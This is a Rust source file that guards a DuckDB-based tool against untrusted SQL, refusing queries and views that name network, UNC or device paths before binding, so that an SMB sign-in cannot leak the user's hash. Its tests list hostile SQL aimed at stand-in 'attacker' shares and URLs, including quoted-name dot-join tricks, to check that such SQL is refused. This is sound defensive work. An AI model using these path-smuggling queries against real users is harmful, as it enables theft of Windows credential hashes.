//! What DuckDB SQL from someone else would open, checked before DuckDB
//! binds it.
//!
//! SQL can come from someone else: a view or macro stored in a DuckDB file,
//! a SQL step or a calculated column in a shared recipe. Its file readers
//! (`read_text`, `read_csv`, `FROM 'x.csv'`, …) can name a network share.
//! On Windows DuckDB looks a path up (it opens it to find its real name)
//! before it compares it with the confined session's allowlist
//! ([`crate::confined`]), and looking up `\\host\share\x` is an SMB sign-in
//! that sends the user's hash to `host` (HDS-088). The allowlist stops the
//! read; only a check before DuckDB binds the query stops the sign-in.
//!
//! The check reads the query with DuckDB's own parser
//! (`json_serialize_sql`, which parses and does not bind: no file is
//! touched) and refuses it when:
//!
//! - a table name (which DuckDB may read as a file, `FROM 'x.csv'`), any
//!   part of a qualified name or dot-joined run of its parts (DuckDB joins
//!   the parts of a name it cannot find with `.` and reads that as a file:
//!   `"//h/s/x".csv` is `//h/s/x.csv`), or a string literal given to a
//!   table function is not a local path
//!   ([`hds_core::local_path`]); with [`Literals::All`] every string
//!   literal is checked;
//! - a table function's positional argument is not a literal (or a list of
//!   literals), so the path is only known when it runs;
//! - it calls `query`/`query_table` (SQL or a name held in a string), a
//!   function that registers external resources, or any macro the user's
//!   catalogue holds (a macro's body is SQL from the same author, not
//!   checked here);
//! - a view it reads fails the same check (views are followed to any
//!   depth, by name in every attached database; a string given to a table
//!   function is followed as a view name too, because `pragma_table_info`,
//!   `pragma_show` and their kind bind the view a string names), or a
//!   query or definition
//!   cannot be read. Statements other than queries cannot be read and are
//!   refused.
//!
//! Text that only looks like a path elsewhere (a filter value, a computed
//! column) is data, not a file, and is accepted with [`Literals::PathsOnly`].

use duckdb::Connection;
use serde_json::Value;
use std::collections::HashSet;

/// Views are followed this deep before the check gives up (and refuses).
const MAX_VIEWS: usize = 256;

/// Table functions refused whatever their arguments: they run SQL held in
/// text, or register resources outside the query.
const REFUSED_TABLE_FUNCTIONS: &[&str] = &[
    "query",
    "query_table",
    "create_external_resource",
    "register_external_resource",
    "register_external_resource_type",
    "deregister_external_resource",
    "destroy_external_resource",
    "add_grammar_extension",
    "remove_grammar_extension",
];

/// Table functions that open no file, so their positional arguments may be
/// computed (`unnest(list)`, `range(n)`); what they are given is still
/// checked.
const COMPUTED_ARGS_OK: &[&str] = &["unnest", "range", "generate_series"];

/// Which string literals must be local paths.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Literals {
    /// Only those given to a table function (the readers' path arguments).
    PathsOnly,
    /// Every string literal in the query (a view previewed with one click).
    All,
}

/// Why a query or view was refused, for a message to the user.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Refusal(pub String);

impl std::fmt::Display for Refusal {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(&self.0)
    }
}

type GuardResult<T> = Result<T, Refusal>;

/// [`check_query`] with [`Literals::PathsOnly`], as the error the confined
/// sessions report: SQL from a DuckDB file or a recipe is not run.
pub fn check(conn: &Connection, query: &str) -> crate::FileEngineResult<()> {
    check_query(conn, query, Literals::PathsOnly).map_err(|r| {
        crate::FileEngineError::Query(format!(
            "not opened: {r}. SQL that may come from someone else (a DuckDB file's views, a recipe) \
             may only read files on this computer, named as text"
        ))
    })
}

/// SQL that runs with DuckDB's full file access but may come from someone
/// else: a pipeline's local SQL and Copy activities (a pipeline file can
/// arrive with a Git pull). Reading local files is what such SQL is for, so
/// only network and device paths are refused, before DuckDB binds any of
/// it:
///
/// - a query (and every statement of a script is checked before any runs)
///   goes through [`check_query`] with [`Literals::PathsOnly`];
/// - any other statement (`CREATE TABLE … AS`, `INSERT`, `COPY`, `ATTACH`,
///   …) must not hold a string or a quoted name (alone or dot-joined with
///   the parts next to it) that is not a local path, even as data, and every
///   part of it that DuckDB's parser reads as a query (from a `SELECT`,
///   `WITH`, `FROM` or `VALUES` to the end of its parentheses or of the
///   statement) goes through [`check_query`] too.
///
/// A part of a non-query statement that DuckDB cannot read as a query on
/// its own (for example after `RETURNING`) is checked only lexically, so a
/// path computed there when it runs is not caught.
pub fn check_unconfined(conn: &Connection, sql: &str) -> crate::FileEngineResult<()> {
    let refuse = |r: Refusal| {
        crate::FileEngineError::Query(format!(
            "not run: {r}. A pipeline's SQL may come from someone else (a shared project) and may \
             only read and write files on this computer, named as text"
        ))
    };
    for stmt in crate::sql_text::split_statements(sql) {
        if crate::sql_text::is_row_returning(&stmt) {
            check_query(conn, &stmt, Literals::PathsOnly).map_err(refuse)?;
            continue;
        }
        lexical_paths(&stmt).map_err(refuse)?;
        for slice in query_slices(&stmt) {
            if parse(conn, slice).is_some() {
                check_query(conn, slice, Literals::PathsOnly).map_err(refuse)?;
            }
        }
    }
    Ok(())
}

/// Every string and quoted name in `stmt` (with the bare or quoted names
/// dot-joined to it) must be a local path.
fn lexical_paths(stmt: &str) -> GuardResult<()> {
    use crate::sql_text::{Dialect, TokenKind, tokenize};
    let check = |text: &str| {
        hds_core::local_path::check_str(text)
            .map_err(|e| Refusal(format!("the statement names {e}")))
    };
    let tokens: Vec<_> = tokenize(stmt, Dialect::DuckDb)
        .into_iter()
        .filter(|t| !t.is_trivia())
        .collect();
    let mut chain: Vec<String> = Vec::new();
    let mut after_dot = false;
    let flush = |chain: &mut Vec<String>| -> GuardResult<()> {
        for start in 0..chain.len() {
            for end in start + 1..=chain.len() {
                check(&chain[start..end].join("."))?;
            }
        }
        chain.clear();
        Ok(())
    };
    for t in &tokens {
        let text = t.text(stmt);
        match t.kind {
            TokenKind::Str => {
                let inner = text.strip_prefix('\'').unwrap_or(text);
                let inner = inner.strip_suffix('\'').unwrap_or(inner);
                check(&inner.replace("''", "'"))?;
            }
            TokenKind::EscapeStr => {
                let inner = text.get(1..).unwrap_or_default();
                let inner = inner.strip_prefix('\'').unwrap_or(inner);
                let inner = inner.strip_suffix('\'').unwrap_or(inner);
                check(inner)?;
                check(
                    &inner
                        .replace("\\\\", "\\")
                        .replace("\\'", "'")
                        .replace("''", "'"),
                )?;
            }
            TokenKind::DollarStr => {
                let tag = text[1..].find('$').map_or(0, |i| i + 2);
                let inner = text
                    .get(tag..text.len().saturating_sub(tag))
                    .unwrap_or(text);
                check(inner)?;
            }
            _ => {}
        }
        let part = match t.kind {
            TokenKind::QuotedIdent => {
                let inner = text.strip_prefix('"').unwrap_or(text);
                let inner = inner.strip_suffix('"').unwrap_or(inner);
                check(&inner.replace("\"\"", "\""))?;
                Some(inner.replace("\"\"", "\""))
            }
            TokenKind::Word => Some(text.to_string()),
            _ => None,
        };
        match part {
            Some(p) if after_dot || chain.is_empty() => {
                chain.push(p);
                after_dot = false;
            }
            Some(p) => {
                flush(&mut chain)?;
                chain.push(p);
            }
            None if t.kind == TokenKind::Other && text == "." && !chain.is_empty() => {
                after_dot = true
            }
            None => {
                flush(&mut chain)?;
                after_dot = false;
            }
        }
    }
    flush(&mut chain)
}

/// The parts of `stmt` that may be queries: from each `SELECT`, `WITH`,
/// `FROM` or `VALUES` to the end of the parentheses it is in (or of the
/// statement).
fn query_slices(stmt: &str) -> Vec<&str> {
    use crate::sql_text::{Dialect, TokenKind, tokenize};
    let tokens = tokenize(stmt, Dialect::DuckDb);
    let mut out = Vec::new();
    for (i, t) in tokens.iter().enumerate() {
        let starts = t.kind == TokenKind::Word
            && matches!(
                t.text(stmt).to_ascii_lowercase().as_str(),
                "select" | "with" | "from" | "values"
            );
        if !starts {
            continue;
        }
        let mut depth = 0usize;
        let mut end = stmt.len();
        for u in &tokens[i..] {
            match u.kind {
                TokenKind::Open => depth += 1,
                TokenKind::Close if depth == 0 => {
                    end = u.start;
                    break;
                }
                TokenKind::Close => depth -= 1,
                TokenKind::Semicolon if depth == 0 => {
                    end = u.start;
                    break;
                }
                _ => {}
            }
        }
        out.push(stmt[t.start..end].trim_end());
    }
    out
}

fn duck(e: duckdb::Error) -> Refusal {
    Refusal(format!("it could not be checked ({e})"))
}

/// Refuse `query` (one or more statements) when it, or a view it reads,
/// could open something that is not on this computer's own disks.
pub fn check_query(conn: &Connection, query: &str, literals: Literals) -> GuardResult<()> {
    let tree = parse(conn, query).ok_or_else(|| {
        Refusal("it could not be checked: only queries (SELECT, WITH, VALUES, DESCRIBE, …) can run here".into())
    })?;
    let macros = macros(conn)?;
    let mut walk = Walk::new(&macros, literals);
    walk.value(&tree);
    if let Some(why) = walk.problem {
        return Err(Refusal(format!("the query {why}")));
    }
    let mut pending = Vec::new();
    for table in walk.tables.into_iter().collect::<HashSet<_>>() {
        pending.extend(view_sql(conn, None, None, &table)?);
    }
    follow(conn, pending, &macros, literals)
}

/// Refuse the view `schema.name` of `database` when its SQL (or that of a
/// view it reads) could open something that is not on this computer's own
/// disks. Tables and unknown names pass: they run no stored SQL.
pub fn check_view(
    conn: &Connection,
    database: &str,
    schema: &str,
    name: &str,
    literals: Literals,
) -> GuardResult<()> {
    let first = view_sql(conn, Some(database), Some(schema), name)?;
    if first.is_empty() {
        return Ok(());
    }
    let macros = macros(conn)?;
    follow(conn, first, &macros, literals)
}

fn follow(
    conn: &Connection,
    mut pending: Vec<ViewRow>,
    macros: &HashSet<String>,
    literals: Literals,
) -> GuardResult<()> {
    let mut seen: HashSet<(String, String, String)> = HashSet::new();
    while let Some((db, sch, view, sql)) = pending.pop() {
        if !seen.insert((db.clone(), sch.clone(), view.clone())) {
            continue;
        }
        if seen.len() > MAX_VIEWS {
            return Err(Refusal("its views nest too deeply to check".into()));
        }
        let unreadable = || {
            Refusal(format!(
                "the definition of the view {view} could not be read"
            ))
        };
        let query = view_query(&sql).ok_or_else(unreadable)?;
        let tree = parse(conn, query).ok_or_else(unreadable)?;
        let mut walk = Walk::new(macros, literals);
        walk.value(&tree);
        if let Some(why) = walk.problem {
            return Err(Refusal(format!("the view {view} {why}")));
        }
        for table in walk.tables.into_iter().collect::<HashSet<_>>() {
            pending.extend(view_sql(conn, None, None, &table)?);
        }
    }
    Ok(())
}

type ViewRow = (String, String, String, String);

/// Views named `name` (in `database`/`schema` when given): database,
/// schema, name and their `CREATE VIEW` text. Reading the catalogue binds
/// no view.
fn view_sql(
    conn: &Connection,
    database: Option<&str>,
    schema: Option<&str>,
    name: &str,
) -> GuardResult<Vec<ViewRow>> {
    let mut stmt = conn
        .prepare(
            "SELECT database_name, schema_name, view_name, sql FROM duckdb_views() \
             WHERE NOT internal AND lower(view_name) = lower(?1) \
             AND (?2 IS NULL OR database_name = ?2) AND (?3 IS NULL OR schema_name = ?3)",
        )
        .map_err(duck)?;
    let rows = stmt
        .query_map(duckdb::params![name, database, schema], |r| {
            Ok((
                r.get::<_, String>(0)?,
                r.get::<_, String>(1)?,
                r.get::<_, String>(2)?,
                r.get::<_, Option<String>>(3)?.unwrap_or_default(),
            ))
        })
        .map_err(duck)?;
    rows.collect::<Result<Vec<_>, _>>().map_err(duck)
}

/// Names of every macro (scalar or table) that is not built in.
fn macros(conn: &Connection) -> GuardResult<HashSet<String>> {
    let mut stmt = conn
        .prepare(
            "SELECT DISTINCT lower(function_name) FROM duckdb_functions() \
             WHERE NOT internal AND function_type IN ('macro', 'table_macro')",
        )
        .map_err(duck)?;
    let rows = stmt
        .query_map([], |r| r.get::<_, String>(0))
        .map_err(duck)?;
    rows.collect::<Result<HashSet<_>, _>>().map_err(duck)
}

/// DuckDB's parse of `query`, or `None` when it does not parse (or is not
/// a query).
fn parse(conn: &Connection, query: &str) -> Option<Value> {
    let json: String = conn
        .query_row("SELECT json_serialize_sql(?::VARCHAR)", [query], |r| {
            r.get(0)
        })
        .ok()?;
    let value: Value = serde_json::from_str(&json).ok()?;
    (value["error"].as_bool() == Some(false)).then_some(value)
}

/// Skip ASCII whitespace.
fn ws(s: &str) -> &str {
    s.trim_start_matches(|c: char| c.is_ascii_whitespace())
}

/// `s` without the keyword `kw` (any case) and the whitespace after it.
fn keyword<'a>(s: &'a str, kw: &str) -> Option<&'a str> {
    let head = s.get(..kw.len())?;
    let rest = &s[kw.len()..];
    (head.eq_ignore_ascii_case(kw) && rest.starts_with(|c: char| c.is_ascii_whitespace()))
        .then(|| ws(rest))
}

/// The rest of `s` after one identifier: `"quoted ""name"""` or a bare word.
fn identifier(s: &str) -> Option<&str> {
    if let Some(body) = s.strip_prefix('"') {
        let mut chars = body.char_indices();
        while let Some((i, c)) = chars.next() {
            if c == '"' {
                if body[i + 1..].starts_with('"') {
                    chars.next();
                } else {
                    return Some(&body[i + 1..]);
                }
            }
        }
        return None;
    }
    let end = s
        .find(|c: char| c.is_ascii_whitespace() || c == '.' || c == '(')
        .unwrap_or(s.len());
    (end > 0).then(|| &s[end..])
}

/// The rest of `s` after a parenthesised column list, quotes respected.
fn column_list(s: &str) -> Option<&str> {
    let body = s.strip_prefix('(')?;
    let mut quote: Option<char> = None;
    let mut depth = 1usize;
    for (i, c) in body.char_indices() {
        match (quote, c) {
            (Some(q), c) if c == q => quote = None,
            (Some(_), _) => {}
            (None, '"' | '\'') => quote = Some(c),
            (None, '(') => depth += 1,
            (None, ')') => {
                depth -= 1;
                if depth == 0 {
                    return Some(&body[i + 1..]);
                }
            }
            _ => {}
        }
    }
    None
}

/// The query of a `CREATE VIEW name [(columns)] AS query;` text as DuckDB
/// stores it in `duckdb_views().sql`.
fn view_query(sql: &str) -> Option<&str> {
    let mut s = keyword(ws(sql), "CREATE")?;
    if let Some(r) = keyword(s, "OR").and_then(|r| keyword(r, "REPLACE")) {
        s = r;
    }
    if let Some(r) = keyword(s, "TEMPORARY").or_else(|| keyword(s, "TEMP")) {
        s = r;
    }
    s = keyword(s, "VIEW")?;
    if let Some(r) = keyword(s, "IF")
        .and_then(|r| keyword(r, "NOT"))
        .and_then(|r| keyword(r, "EXISTS"))
    {
        s = r;
    }
    loop {
        s = ws(identifier(s)?);
        match s.strip_prefix('.') {
            Some(r) => s = ws(r),
            None => break,
        }
    }
    if s.starts_with('(') {
        s = ws(column_list(s)?);
    }
    let query = keyword(s, "AS")?.trim_end();
    let query = query.strip_suffix(';').unwrap_or(query).trim_end();
    (!query.is_empty()).then_some(query)
}

/// The parts of `text` read as a (possibly qualified, possibly quoted)
/// table name: `db.main."odd.name"` gives `db`, `main` and `odd.name`.
/// Over-approximates: every part is followed, so a part that names a view
/// anywhere is checked.
fn name_parts(text: &str) -> Vec<String> {
    let mut parts = Vec::new();
    let mut part = String::new();
    let mut quoted = false;
    let mut chars = text.trim().chars().peekable();
    while let Some(c) = chars.next() {
        match (quoted, c) {
            (true, '"') if chars.peek() == Some(&'"') => {
                chars.next();
                part.push('"');
            }
            (_, '"') => quoted = !quoted,
            (false, '.') => parts.push(std::mem::take(&mut part)),
            _ => part.push(c),
        }
    }
    parts.push(part);
    let mut out: Vec<String> = parts
        .into_iter()
        .map(|p| p.trim().to_string())
        .filter(|p| !p.is_empty())
        .collect();
    // The whole text too, in case a view's own name holds a dot.
    let whole = text.trim();
    if !whole.is_empty() && !out.iter().any(|p| p == whole) {
        out.push(whole.to_string());
    }
    out
}

struct Walk<'a> {
    macros: &'a HashSet<String>,
    literals: Literals,
    /// How many table-function argument lists the walk is inside.
    in_table_function: usize,
    /// Names of the tables (or views) the query reads.
    tables: Vec<String>,
    problem: Option<String>,
}

impl<'a> Walk<'a> {
    fn new(macros: &'a HashSet<String>, literals: Literals) -> Self {
        Self {
            macros,
            literals,
            in_table_function: 0,
            tables: Vec::new(),
            problem: None,
        }
    }

    fn fail(&mut self, why: String) {
        if self.problem.is_none() {
            self.problem = Some(why);
        }
    }

    fn path(&mut self, text: &str) {
        if let Err(e) = hds_core::local_path::check_str(text) {
            self.fail(format!("names {e}"));
        }
    }

    fn table(&mut self, name: &str) {
        if !name.is_empty() {
            self.path(name);
            self.tables.push(name.to_string());
        }
    }

    /// A table reference (`BASE_TABLE`, `SHOW_REF`). When DuckDB cannot find
    /// a name in its catalogue it joins every part of it with `.` and reads
    /// the result as a file (`ReplacementScan::GetFullPath`): `"//h/s/x".csv`
    /// opens `//h/s/x.csv`. So every part, and every dot-joined run of
    /// parts, must be a local path; a part that is not plain text cannot be
    /// checked and is refused.
    fn table_ref(&mut self, m: &serde_json::Map<String, Value>) {
        let mut parts: Vec<&str> = Vec::new();
        match m.get("qualified_name").map(|q| &q["path"]) {
            Some(Value::Array(path)) => {
                for part in path {
                    match part.as_str() {
                        Some(p) => parts.push(p),
                        None => {
                            return self
                                .fail("names a table in a form that cannot be checked".into());
                        }
                    }
                }
            }
            Some(Value::Null) | None => {}
            Some(_) => return self.fail("names a table in a form that cannot be checked".into()),
        }
        if parts.is_empty() {
            for key in ["catalog_name", "schema_name", "table_name"] {
                match m.get(key) {
                    Some(Value::String(p)) => parts.push(p),
                    Some(Value::Null) | None => {}
                    Some(_) => {
                        return self.fail("names a table in a form that cannot be checked".into());
                    }
                }
            }
        }
        let parts: Vec<&str> = parts.into_iter().filter(|p| !p.is_empty()).collect();
        for start in 0..parts.len() {
            for end in start + 1..=parts.len() {
                self.path(&parts[start..end].join("."));
            }
        }
        // The fields DuckDB binds from, in case they ever differ from the path.
        for key in ["catalog_name", "schema_name"] {
            if let Some(p) = m.get(key).and_then(Value::as_str).filter(|p| !p.is_empty()) {
                self.path(p);
            }
        }
        if let Some(t) = m.get("table_name").and_then(Value::as_str) {
            self.table(t);
        }
    }

    fn value(&mut self, v: &Value) {
        match v {
            Value::Object(m) => {
                match m.get("type").and_then(Value::as_str) {
                    Some("TABLE_FUNCTION") => {
                        let f = &m["function"];
                        self.table_function(f);
                        self.in_table_function += 1;
                        self.value(f);
                        self.in_table_function -= 1;
                        for (k, child) in m {
                            if k != "function" {
                                self.value(child);
                            }
                        }
                        return;
                    }
                    Some("BASE_TABLE") | Some("SHOW_REF") => self.table_ref(m),
                    _ => {}
                }
                match m.get("class").and_then(Value::as_str) {
                    Some("CONSTANT") => {
                        if (self.literals == Literals::All || self.in_table_function > 0)
                            && let Some(text) = m["literal"]["text"].as_str()
                            && m["literal"]["kind"].as_str().is_none_or(|k| k == "STRING")
                        {
                            self.path(text);
                            // `pragma_table_info('v')`, `pragma_show('db.s.v')`
                            // and the like bind the view a string names, so
                            // every string a table function is given (and,
                            // with `Literals::All`, every string) is followed
                            // as a possible table or view name.
                            for part in name_parts(text) {
                                self.tables.push(part);
                            }
                        }
                    }
                    Some("FUNCTION") => {
                        let name = m["function_name"]
                            .as_str()
                            .unwrap_or_default()
                            .to_ascii_lowercase();
                        if self.macros.contains(&name) {
                            self.fail(format!("calls the macro {name}, whose SQL is not checked"));
                        }
                    }
                    _ => {}
                }
                for child in m.values() {
                    self.value(child);
                }
            }
            Value::Array(items) => items.iter().for_each(|i| self.value(i)),
            _ => {}
        }
    }

    fn table_function(&mut self, f: &Value) {
        let name = f["function_name"]
            .as_str()
            .unwrap_or_default()
            .to_ascii_lowercase();
        if REFUSED_TABLE_FUNCTIONS.contains(&name.as_str()) {
            return self.fail(format!(
                "runs SQL or a table name held in text, or registers a resource ({name})"
            ));
        }
        if self.macros.contains(&name) {
            return self.fail(format!(
                "calls the table macro {name}, whose SQL is not checked"
            ));
        }
        if COMPUTED_ARGS_OK.contains(&name.as_str()) {
            return;
        }
        let literal = |e: &Value| e["class"].as_str() == Some("CONSTANT");
        for arg in f["arguments"]
            .as_array()
            .map(Vec::as_slice)
            .unwrap_or_default()
        {
            let named = !arg["name"].as_str().unwrap_or_default().is_empty();
            let e = &arg["expression"];
            if named || e["class"].as_str() == Some("COMPARISON") {
                continue;
            }
            let list_of_literals = e["class"].as_str() == Some("FUNCTION")
                && e["function_name"].as_str() == Some("list_value")
                && e["arguments"]
                    .as_array()
                    .is_some_and(|a| a.iter().all(|x| literal(&x["expression"])));
            if !literal(e) && !list_of_literals {
                return self.fail(format!("passes {name} a value computed when it runs"));
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn view_queries_are_read_from_duckdb_create_text() {
        for (sql, query) in [
            ("CREATE VIEW v AS SELECT 1;", "SELECT 1"),
            ("CREATE VIEW main.v AS SELECT 1", "SELECT 1"),
            (r#"CREATE VIEW "odd AS name" AS SELECT 2;"#, "SELECT 2"),
            (
                r#"CREATE VIEW "a""b".c(x, "y AS z") AS SELECT 3, 4;"#,
                "SELECT 3, 4",
            ),
            (
                "create or replace temp view if not exists v AS\nSELECT 5 ;",
                "SELECT 5",
            ),
        ] {
            assert_eq!(view_query(sql), Some(query), "{sql}");
        }
        for bad in [
            "SELECT 1",
            "CREATE TABLE t AS SELECT 1",
            "CREATE VIEW v",
            r#"CREATE VIEW "v AS SELECT 1"#,
        ] {
            assert_eq!(view_query(bad), None, "{bad}");
        }
    }

    /// Parsing only: none of these paths exists or is looked up, on any
    /// platform (the check runs before DuckDB binds the query).
    #[test]
    fn windows_network_and_device_paths_are_refused_without_binding() {
        let c = Connection::open_in_memory().expect("duckdb");
        c.execute_batch(
            "CREATE TABLE t AS SELECT 1 AS a, 'x' AS s;
             CREATE MACRO m() AS 1;
             CREATE MACRO tm() AS TABLE SELECT 1 AS a;",
        )
        .expect("fixture");
        let paths = [
            r"\\attacker\share\x.csv",
            "//attacker/share/x.csv",
            r"\/attacker\share\x.csv",
            r"\\?\UNC\attacker\share\x.csv",
            r"\\.\pipe\x",
            r"\??\UNC\attacker\share\x.csv",
            "/??/UNC/attacker/share/x.csv",
            r"\\attacker@SSL@443\share\x.csv",
            "  //attacker/share/x.csv",
            "http://attacker/x.csv",
            "file://attacker/share/x.csv",
        ];
        for p in paths {
            let lit = format!("'{}'", p.replace('\'', "''"));
            for sql in [
                format!("SELECT * FROM read_text({lit})"),
                format!("SELECT * FROM read_csv_auto({lit}, header = true)"),
                format!("SELECT * FROM read_csv_auto(['ok.csv', {lit}])"),
                format!("SELECT * FROM {lit}"),
                format!("SELECT * FROM t WHERE a IN (SELECT 1 FROM read_parquet({lit}))"),
                format!("SELECT (SELECT count(*) FROM glob({lit})) AS n"),
                format!("WITH x AS (SELECT * FROM read_blob({lit})) SELECT * FROM x"),
                format!("DESCRIBE SELECT * FROM {lit}"),
                format!("SELECT 1; SELECT * FROM read_text({lit})"),
            ] {
                let e = check_query(&c, &sql, Literals::PathsOnly).expect_err(&sql);
                assert!(
                    e.0.contains("only files on this computer's own disks"),
                    "{sql}: {e}"
                );
            }
            // DuckDB joins every part of a table name it cannot find with
            // '.' and reads the result as a file (ReplacementScan::GetFullPath):
            // `"//h/s/x".csv` opens //h/s/x.csv.
            let Some(stem) = p.strip_suffix(".csv") else {
                continue;
            };
            let id = format!("\"{}\"", stem.replace('"', "\"\""));
            for sql in [
                format!("SELECT * FROM {id}.csv"),
                format!("SELECT * FROM {id}.\"csv\""),
                format!("SELECT * FROM {id}.c.csv"),
                format!("SELECT * FROM memory.{id}.csv"),
                format!("SELECT * FROM a.b.{id}.csv"),
                format!("SELECT * FROM t, {id}.parquet"),
                format!("SELECT * FROM {id}.json"),
                format!("SUMMARIZE {id}.csv"),
                format!("DESCRIBE {id}.csv"),
                format!("SHOW {id}.csv"),
                format!("SELECT * FROM t WHERE a IN (SELECT 1 FROM {id}.csv)"),
            ] {
                let e = check_query(&c, &sql, Literals::PathsOnly).expect_err(&sql);
                assert!(
                    e.0.contains("only files on this computer's own disks"),
                    "{sql}: {e}"
                );
            }
        }
        for sql in [
            "SELECT * FROM read_text(concat('//attacker', '/x'))",
            "SELECT * FROM read_text('//attacker/' || 'x')",
            "SELECT * FROM read_text('//attacker/x'::VARCHAR)",
            "SELECT * FROM read_text([concat('//', 'h/x')])",
            "SELECT * FROM read_text(getvariable('p'))",
            "SELECT * FROM query('SELECT 1')",
            "SELECT * FROM query_table('t')",
            "SELECT m()",
            "SELECT * FROM t WHERE a = main.m()",
            "SELECT * FROM tm()",
            "CREATE TABLE x AS SELECT 1",
            "COPY t TO 'x.csv'",
            "ATTACH '//attacker/share/x.duckdb'",
            "not sql",
        ] {
            assert!(check_query(&c, sql, Literals::PathsOnly).is_err(), "{sql}");
        }
        for ok in [
            "SELECT * FROM t",
            "SELECT * FROM main.t",
            "SELECT * FROM memory.main.t",
            r#"SELECT * FROM "memory"."main"."t""#,
            "SELECT * FROM data.csv",
            r#"SELECT * FROM "C:\data\x".csv"#,
            "SELECT * FROM read_csv_auto('data/x.csv', delim = ',')",
            r"SELECT * FROM read_csv_auto(['C:\data\a.csv', 'C:/data/b.csv'])",
            "SELECT * FROM 'local.parquet'",
            "SELECT * FROM t WHERE s <> '//not/a/file' AND s NOT LIKE 'https://%'",
            r"SELECT '\\server\share\' || s AS link FROM t",
            "SELECT * FROM unnest([1, 2])",
            "SELECT * FROM range((SELECT count(*) FROM t))",
            "DESCRIBE t",
            "SUMMARIZE t",
            "VALUES (1)",
        ] {
            check_query(&c, ok, Literals::PathsOnly).unwrap_or_else(|e| panic!("{ok}: {e}"));
        }
        // Every literal is a path for a one-click preview.
        assert!(check_query(&c, "SELECT * FROM t WHERE s <> '//h/x'", Literals::All).is_err());
    }

    /// Pipeline SQL keeps its file access but may not name a network path,
    /// in any statement. Parsing and token reading only: nothing is looked up.
    #[test]
    fn unconfined_sql_may_not_name_network_paths() {
        let c = Connection::open_in_memory().expect("duckdb");
        c.execute_batch("CREATE TABLE t AS SELECT 1 AS a")
            .expect("fixture");
        for bad in [
            r"SELECT * FROM read_text('\\h\s\x')",
            r"CREATE TABLE x AS SELECT * FROM read_text('\\h\s\x')",
            "CREATE TABLE x AS SELECT * FROM read_text('/' || '/h/s/x')",
            "INSERT INTO t SELECT 1 FROM t WHERE a IN (SELECT 1 FROM read_text(concat('/', '/h/x')))",
            "CREATE TABLE x AS SELECT * FROM \"//h/s/x\".csv",
            "CREATE TABLE x AS SELECT * FROM \"//h/s/x\" . csv",
            "COPY t TO '//h/s/x.csv'",
            "COPY t FROM '\\\\?\\UNC\\h\\s\\x.csv'",
            r"COPY t TO E'\\\\h\\s\\x.csv'",
            "COPY t TO $$//h/s/x.csv$$",
            "COPY t TO $p$//h/s/x.csv$p$",
            "ATTACH '//h/s/x.duckdb' AS y",
            "INSERT INTO t VALUES (1); COPY t TO '//h/x'",
            "CREATE MACRO m() AS TABLE SELECT * FROM query('SELECT 1')",
            "DELETE FROM t WHERE a IN (SELECT 1 FROM query_table('t'))",
        ] {
            let e = check_unconfined(&c, bad).expect_err(bad).to_string();
            assert!(e.contains("not run"), "{bad}: {e}");
        }
        for ok in [
            "SELECT * FROM t",
            "CREATE TABLE x AS SELECT * FROM t",
            "INSERT INTO t VALUES (2)",
            "DELETE FROM t WHERE a = 3",
            "UPDATE t SET a = 4 WHERE a = 2",
            "COPY t TO 'out.csv'",
            r"COPY t TO 'C:\data\out.csv' (HEADER)",
            "CREATE TABLE y AS SELECT * FROM read_csv_auto('data/x.csv')",
            r"SELECT '\\server\share' AS link",
        ] {
            check_unconfined(&c, ok).unwrap_or_else(|e| panic!("{ok}: {e}"));
        }
    }

    #[test]
    fn views_are_followed_to_any_depth() {
        let d = tempfile::tempdir().expect("tmp");
        let csv = d.path().join("x.csv");
        std::fs::write(&csv, "a\n1\n").expect("write");
        let net = format!("'/{}'", csv.display().to_string().replace('\'', "''"));
        let c = Connection::open_in_memory().expect("duckdb");
        c.execute_batch(&format!(
            "CREATE TABLE t AS SELECT 1 AS a;
             CREATE VIEW plain AS SELECT * FROM t;
             CREATE VIEW leak AS SELECT * FROM read_csv_auto({net});
             CREATE VIEW \"odd AS name\" AS SELECT * FROM leak;
             CREATE VIEW deep AS SELECT * FROM plain WHERE a IN (SELECT a FROM \"odd AS name\");"
        ))
        .expect("fixture");
        check_view(&c, "memory", "main", "plain", Literals::PathsOnly).expect("plain");
        check_view(&c, "memory", "main", "t", Literals::PathsOnly).expect("table");
        for v in ["leak", "odd AS name", "deep"] {
            let e = check_view(&c, "memory", "main", v, Literals::PathsOnly).expect_err(v);
            assert!(e.0.contains("the view leak names"), "{v}: {e}");
        }
        let e =
            check_query(&c, "SELECT * FROM plain, deep", Literals::PathsOnly).expect_err("query");
        assert!(e.0.contains("the view leak names"), "{e}");
        // Table functions that take a table or view name as text bind that
        // view: the name is followed like a table name.
        c.execute_batch(
            "CREATE VIEW by_info AS SELECT * FROM pragma_table_info('memory.main.leak');
             CREATE VIEW by_show AS SELECT * FROM pragma_show('\"odd AS name\"');",
        )
        .expect("fixture");
        for literals in [Literals::PathsOnly, Literals::All] {
            for sql in [
                "SELECT * FROM pragma_table_info('leak')",
                "SELECT * FROM pragma_show('main.leak')",
                r#"SELECT * FROM pragma_table_info('"memory"."main"."LEAK"')"#,
                "SELECT * FROM pragma_table_info('deep')",
                "SELECT * FROM by_info",
                "SELECT * FROM by_show",
            ] {
                let e = check_query(&c, sql, literals).expect_err(sql);
                assert!(e.0.contains("the view leak names"), "{sql}: {e}");
            }
            check_query(&c, "SELECT * FROM pragma_table_info('plain')", literals)
                .expect("plain info");
        }
    }
}
